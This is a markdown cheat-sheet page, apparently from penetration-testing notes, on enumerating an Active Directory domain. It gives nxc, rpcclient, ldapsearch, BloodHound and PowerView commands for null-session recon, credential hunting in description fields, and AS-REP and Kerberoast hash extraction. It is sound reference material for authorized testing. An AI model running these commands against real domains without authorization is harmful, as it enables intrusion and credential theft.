---
title: Enumeration
description: Unauthenticated recon against a domain controller, full enumeration with any valid credential, BloodHound collection, and deeper LDAP enumeration.
status: unverified
origin: privilege-escalation/active-directory-privesc.md §1–2, §15
related:
  - active-directory/roasting
  - active-directory/acl-abuse
  - information-gathering/service-enumeration
sources:
  - bloodhound
---

## Unauthenticated / low-info recon

```bash
# DNS / domain basics
nslookup -type=SRV _ldap._tcp.dc._msdcs.DOMAIN DC_IP
nmap -p 88,389,445,135,3268,5985 -sV DC_IP

# Null / guest session enumeration
nxc smb DC_IP -u '' -p '' --shares
nxc smb DC_IP -u 'guest' -p '' --users --rid-brute 10000
enum4linux-ng -A DC_IP
rpcclient -U "" -N DC_IP        # enumdomusers, querydominfo, enumdomgroups
ldapsearch -x -H ldap://DC_IP -b "DC=corp,DC=local"

# Anonymous LDAP user/pass policy
nxc ldap DC_IP -u '' -p '' --users
nxc smb DC_IP -u '' -p '' --pass-pol
```

## With any valid credential — enumerate everything

```bash
# Users, groups, shares, sessions, password policy
nxc smb DC_IP -u USER -p PASS --users --groups --shares --sessions --pass-pol
nxc ldap DC_IP -u USER -p PASS --bloodhound -c all --dns-server DC_IP

# BloodHound collection
bloodhound-python -u USER -p PASS -d DOMAIN -ns DC_IP -c All --zip
# or on Windows:   .\SharpHound.exe -c All
# Then import the zip into BloodHound and run:
#   "Shortest paths to Domain Admins", "Find Kerberoastable", "Owned → high value"

# PowerView (Windows)
PS> Get-DomainUser -SPN | select samaccountname
PS> Get-DomainComputer | select name,operatingsystem
PS> Get-DomainGroupMember "Domain Admins"
PS> Find-InterestingDomainAcl -ResolveGUIDs
PS> Get-DomainObjectAcl -Identity USER -ResolveGUIDs
```

## Deeper enumeration

```bash
# Users / computers / descriptions (creds often sit in description fields)
nxc ldap DC_IP -u USER -p PASS -M get-desc-users
ldapsearch -x -H ldap://DC_IP -D 'USER@DOMAIN' -w PASS -b "DC=corp,DC=local" "(objectClass=user)" sAMAccountName description
# Pre-Windows2000 / machine accounts, AS-REP/SPN flags
nxc ldap DC_IP -u USER -p PASS --asreproast out --kerberoasting out
# MachineAccountQuota (can you add computer objects? default 10)
nxc ldap DC_IP -u USER -p PASS -M maq
# ADExplorer snapshot / ldapdomaindump
ldapdomaindump -u 'DOMAIN\USER' -p PASS DC_IP
```
